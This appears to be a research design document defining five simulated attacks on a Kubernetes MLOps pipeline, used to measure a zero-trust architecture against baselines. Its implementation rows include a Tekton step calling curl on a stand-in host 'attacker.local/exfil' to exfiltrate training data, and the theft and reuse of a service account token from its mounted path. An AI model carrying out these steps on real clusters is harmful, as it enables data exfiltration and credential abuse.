# Attack Scenario Definitions

## Overview

Five controlled attack simulations targeting different stages of the MLOps pipeline. All attacks are implementable in standard Kubernetes without custom kernel modules or hardware exploits.

---

## Attack 1: Compromised CI Pipeline

| Attribute | Value |
|---|---|
| **ID** | ATK-01 |
| **Target** | CI/CD pipeline (Tekton) |
| **Scenario** | Attacker gains write access to Tekton Pipeline definition. Inserts malicious task that exfiltrates training data. |
| **Implementation** | Modify TektonTask to add `curl https://attacker.local/exfil` step. Trigger pipeline. |
| **ZTEA defense** | NetworkPolicy on `cicd` namespace blocks egress to non-approved destinations. Falco detects unexpected outbound connection. Git commit signing prevents unsigned pipeline changes. |
| **Measured metrics** | SEC-02 (lateral movement), SEC-05 (unauthorized communication) |
| **Expected result** | B1: exfiltration succeeds. B2: exfiltration succeeds (no egress policy). ZTEA: blocked + alerted. |
| **Script** | `experiments/attacks/attack-01-compromised-ci.sh` |

---

## Attack 2: Tampered Container Image

| Attribute | Value |
|---|---|
| **ID** | ATK-02 |
| **Target** | Container registry (Harbor) |
| **Scenario** | Attacker pushes modified inference container image to registry, bypassing the build pipeline. |
| **Implementation** | Build image locally with injected backdoor, push directly to Harbor (bypass Tekton). kubectl apply with this image. |
| **ZTEA defense** | Cosign admission webhook rejects image (no valid signature from CI pipeline key). Gatekeeper rejects image (source not from approved pipeline). |
| **Measured metrics** | SEC-01 (unauthorized deployment detection) |
| **Expected result** | B1: deployment admitted. B2: deployment admitted (no signature check). ZTEA: rejected at admission. |
| **Script** | `experiments/attacks/attack-02-tampered-image.sh` |

---

## Attack 3: Unauthorized Pod Communication

| Attribute | Value |
|---|---|
| **ID** | ATK-03 |
| **Target** | Cross-namespace network boundary |
| **Scenario** | Pod in `edge-node-1` attempts to communicate with pod in `training` namespace. |
| **Implementation** | `kubectl exec` into edge inference pod → `curl http://training-svc.training.svc.cluster.local:5000`. |
| **ZTEA defense** | Default-deny NetworkPolicy blocks request. Cilium L7 policy denies. mTLS prevents connection (no valid SVID for cross-boundary). Hubble logs denied flow. |
| **Measured metrics** | SEC-02, SEC-05 |
| **Expected result** | B1: connection succeeds. B2: connection denied (basic NetworkPolicy). ZTEA: denied + logged + alerted. |
| **Script** | `experiments/attacks/attack-03-unauthorized-comm.sh` |

---

## Attack 4: Stolen Service Account Token

| Attribute | Value |
|---|---|
| **ID** | ATK-04 |
| **Target** | Kubernetes API authentication |
| **Scenario** | Attacker obtains projected SA token from training pod. Attempts to use it from outside pod context. |
| **Implementation** | Extract token from `/var/run/secrets/kubernetes.io/serviceaccount/token`. Use `kubectl --token=<stolen>` from different context. |
| **ZTEA defense** | Bound SA tokens (audience-restricted, time-limited). Token expires after pod deletion. RBAC limits scope to `training` only. Audit log captures external usage. |
| **Measured metrics** | TRUST-02 (identity verification failure) |
| **Expected result** | B1: token accepted with broad access. B2: token accepted with limited RBAC. ZTEA: token rejected (audience mismatch) or severely scope-limited + audit entry. |
| **Script** | `experiments/attacks/attack-04-stolen-token.sh` |

---

## Attack 5: Unauthorized Edge Node Impersonation

| Attribute | Value |
|---|---|
| **ID** | ATK-05 |
| **Target** | Edge deployment trust boundary |
| **Scenario** | Attacker creates namespace `edge-node-fake`, creates SA, attempts to pull and serve production model. |
| **Implementation** | Create namespace + SA → pull model from MinIO → deploy inference server. |
| **ZTEA defense** | Namespace creation requires cluster-admin (RBAC). SPIRE attestation fails (unregistered workload). Model pull from MinIO requires registered SPIFFE identity. Gatekeeper blocks pod creation in unregistered namespace. |
| **Measured metrics** | SEC-01, TRUST-01, TRUST-02 |
| **Expected result** | B1: full access to model. B2: partial block (RBAC). ZTEA: blocked at multiple layers. |
| **Script** | `experiments/attacks/attack-05-edge-impersonation.sh` |

---

## Attack Execution Protocol

1. Each attack script is idempotent and self-contained.
2. Each script records: timestamp, attack action, expected result, actual result, relevant log excerpts.
3. Results are stored as JSON in `evaluation/results/attacks/`.
4. All attack resources are cleaned up after each run.
5. Attacks are executed sequentially (not in parallel) to avoid interference.
